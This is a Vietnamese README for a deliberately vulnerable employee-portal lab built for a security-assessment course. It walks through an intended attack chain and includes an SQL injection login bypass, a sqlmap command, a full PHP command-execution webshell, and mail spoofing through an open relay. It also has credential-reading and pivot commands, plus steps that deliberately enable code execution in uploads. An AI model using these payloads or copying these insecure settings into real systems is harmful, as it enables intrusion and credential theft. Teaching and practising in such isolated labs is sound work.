# SecureCorp Vulnerable Portal — Lab Đánh giá An ninh mạng

Web app mô phỏng cổng thông tin nhân viên của công ty giả định "SecureCorp", chứa chuỗi lỗ hổng (vulnerability chain) được cài đặt có chủ đích, dùng cho bài tập lớn học phần Đánh giá An ninh mạng. **Chỉ triển khai trong môi trường lab cô lập (isolated/air-gapped network), không được public ra Internet thật.**

## Kiến trúc

```
[Host/Attacker] ──port 80/25/143──► [Firewall :10.10.10.1]
                                          │
                         ┌────────────────┴──────────────────┐
                         │ DMZ (10.10.10.0/24)               │
                         │  Web Server    localhost          │
                         │  Mail Server   10.10.10.20        │
                         │  Database      10.10.10.30        │
                         └───────────────────────────────────┘
                                          │
                              [!] LỖ HỔNG: port 389 mở
                                          │
                         ┌────────────────┴──────────────────┐
                         │ Internal (10.10.20.0/24)          │
                         │  AD DC (placeholder) 10.10.20.10  │
                         └───────────────────────────────────┘
```

## Chạy lab

```bash
docker compose up -d --build
docker compose ps          # kiểm tra tất cả Up
docker compose logs -f firewall   # xem firewall log realtime
```

## Truy cập từ host (attacker)

| Dịch vụ | Địa chỉ | Ghi chú |
|---------|---------|---------|
| Web App | http://localhost | qua firewall |
| SMTP | localhost:25 | open relay! |
| IMAP | localhost:143 | no TLS! |
| POP3 | localhost:110 | no TLS! |

## Lỗ hổng có chủ đích

### Web App (localhost)
| # | Lỗ hổng | File | MITRE |
|---|---------|------|-------|
| 1 | SQL Injection | login.php | T1190 |
| 2 | File Upload Bypass → RCE | upload.php | T1505.003 |
| 3 | IDOR | profile.php | T1078 |
| 4 | Credentials in Files | config.php | T1552.001 |
| 5 | Weak Password Hashing (MD5) | DB | T1110.002 |

### Mail Server (10.10.10.20)
| # | Lỗ hổng | MITRE |
|---|---------|-------|
| 1 | Open Relay | T1587 |
| 2 | VRFY User Enum | T1595 |
| 3 | Cleartext Auth (no TLS) | T1557 |
| 4 | Credential Reuse (giống web app) | T1078 |

### Firewall
| # | Lỗ hổng | MITRE |
|---|---------|-------|
| 1 | LDAP port 389 DMZ→Internal mở | T1572 |
| 2 | DNS port 53 DMZ→Internal mở | T1071.004 |

## Chain tấn công đầy đủ

```
1. OSINT: thu thập email, stack công nghệ từ index.php
2. SQLi: bypass login → dump user table → crack MD5
3. Upload bypass (.phtml + spoof MIME via Burp) → webshell → RCE
4. RCE: đọc config.php → lấy LDAP credential
5. Mail: dùng credential đọc hộp thư admin → tìm thêm thông tin
6. Pivot: tunnel qua port 389 (LDAP hole) vào Internal
7. AD Attack: Kerberoasting, ACL abuse, DCSync (cần Windows VM thật)
```

## Kiểm tra lỗ hổng mail server

```bash
# VRFY - user enumeration
nc localhost 25
VRFY admin
VRFY jnguyen
VRFY nonexistent

# Open relay - gửi mail giả mạo
swaks --to victim@example.com \
      --from ceo@securecorp.local \
      --server localhost \
      --body "Internal phishing test"

# IMAP - đọc mail với credential lấy từ RCE
curl -u "admin:Summer2024!" imap://localhost/INBOX
curl -u "svc_webmail:ServiceAcc2024!" imap://localhost/INBOX
```

## Kiểm tra firewall hole (pivot)

```bash
# Từ trong container web (giả lập sau khi có RCE)
docker exec securecorp_web bash -c "nc -zv <FIREWALL_IP> 389 && echo 'PIVOT OK'"
docker exec securecorp_web bash -c "nc -zv <FIREWALL_IP> 445 && echo 'SMB OK' || echo 'SMB BLOCKED'"
```


## 1. Chuỗi Lỗ hổng (Vulnerability Chain) – Ánh xạ MITRE ATT&CK

| # | Lỗ hổng | File | MITRE Technique |
|---|---|---|---|
| 1 | SQL Injection (bypass auth + dump dữ liệu) | `login.php` | T1190 |
| 2 | Mật khẩu yếu (hash MD5) | `db/init.sql` | T1110.002 |
| 3 | IDOR | `admin/profile.php` | hỗ trợ T1078 |
| 4 | Upload File Không giới hạn → RCE | `admin/upload.php` | T1505.003 |
| 5 | Mật khẩu lộ trong file (account LDAP) | `config.php` | T1552.001 |

## 2. Triển khai

### Phương án A — Docker

**Yêu cầu:** Máy đã cài Docker + Docker Compose.

```bash
cd vulnweb
docker compose up -d --build
```

Truy cập: `http://localhost/` — mặc định MySQL sẽ tự import `db/init.sql`.

Kiểm tra log nếu lỗi:
```bash
docker compose logs -f web
docker compose logs -f db
```

### Phương án B — Đưa trực tiếp lên Ubuntu Server trong VMware (đúng kiến trúc DMZ thật của lab)

Thực hiện trên VM Ubuntu Server đã nối vào VMnet2 (DMZ), IP tĩnh `localhost`.

```bash
sudo apt update
sudo apt install apache2 php libapache2-mod-php php-mysqli mysql-server -y

# Copy toàn bộ nội dung thư mục html/ vào webroot
sudo cp -r html/* /var/www/html/
sudo chown -R www-data:www-data /var/www/html/
sudo chmod -R 775 /var/www/html/uploads

# Import database
sudo mysql < db/init.sql

# QUAN TRỌNG: Cho phép PHP thực thi trong thư mục uploads (tạo điều kiện RCE)
sudo cp docker/apache-config.conf /etc/apache2/conf-enabled/uploads.conf
sudo systemctl restart apache2

# Trong config.php, đổi $db_host từ "db" thành "localhost"
sudo sed -i 's/\$db_host = "db"/\$db_host = "localhost"/' /var/www/html/config.php
```

Đặt IP tĩnh (netplan) để khớp sơ đồ lab:
```yaml
# /etc/netplan/00-installer-config.yaml
network:
  ethernets:
    ens33:
      addresses: [localhost/24]
      gateway4: 10.10.10.1
      nameservers:
        addresses: [8.8.8.8]
  version: 2
```
```bash
sudo netplan apply
```

## 3. Kiểm thử nhanh (Red Team self-check trước khi demo)

**Bước 1 — SQLi bypass login:**
```
Username: admin'-- -
Password: (bất kỳ)
```

**Bước 2 — SQLi dump dữ liệu (dùng sqlmap):**
```bash
sqlmap -u "http://localhost/login.php" \
  --data="username=admin&password=test" \
  -p username --dbs --batch
```

**Bước 3 — Upload webshell (sau khi đã login admin):**

Sử dụng file `lab\backdoor.phtml`:
```php
<?php
$command = '';
$output = [];
$exitCode = null;
$error = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $command = is_string($_POST['cmd'] ?? null) ? trim($_POST['cmd']) : '';
    if ($command !== '') {
        if (function_exists('exec')) {
            exec($command . ' 2>&1', $output, $exitCode);
        } else {
            $error = 'PHP đã tắt hàm exec.';
        }
    }
}
?>
<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Lab console</title>
</head>
<body>
  <h1>Lab console</h1>
  <form method="post">
    <label>Lệnh <input type="text" name="cmd" value="<?= htmlspecialchars($command, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') ?>" autofocus></label>
    <button type="submit">Chạy</button>
  </form>
  <?php if ($error !== ''): ?>
    <p><?= htmlspecialchars($error, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') ?></p>
  <?php endif; ?>
  <?php if ($exitCode !== null): ?>
    <p>Exit code: <?= (int)$exitCode ?></p>
    <pre><?= htmlspecialchars(implode("\n", $output), ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') ?></pre>
  <?php endif; ?>
</body>
</html>
```
Upload qua `/admin/upload.php`, sau đó truy cập:
```
http://localhost/uploads/backdoor.phtml?cmd=id
```

**Bước 4 — Đọc config.php lấy credential pivot:**
```
http://localhost/uploads/backdoor.phtml?cmd=cat+../../config.php
```
→ Thu được `LDAP_SVC_USER` / `LDAP_SVC_PASS` để dùng ở Giai đoạn 3 (pivot sang AD qua port 389).

**Bước 5 — IDOR:**
```
http://localhost/admin/profile.php?id=1
http://localhost/admin/profile.php?id=2   (đổi id để xem user khác)
```


## AD thật (cần thêm Windows VM)

Để demo đầy đủ Giai đoạn 3 (AD attack), cần thêm:
- Windows Server 2019/2022 VM, IP: 10.10.20.10, join domain securecorp.local
- Tạo user svc_webmail với password ServiceAcc2024! (trùng credential từ config.php)
- Cấu hình sai AD: Kerberoastable SPN, AS-REP Roasting, ACL abuse (xem hướng dẫn chính)
- Nối VM vào VMnet tương ứng với internal_net (10.10.20.0/24)

---
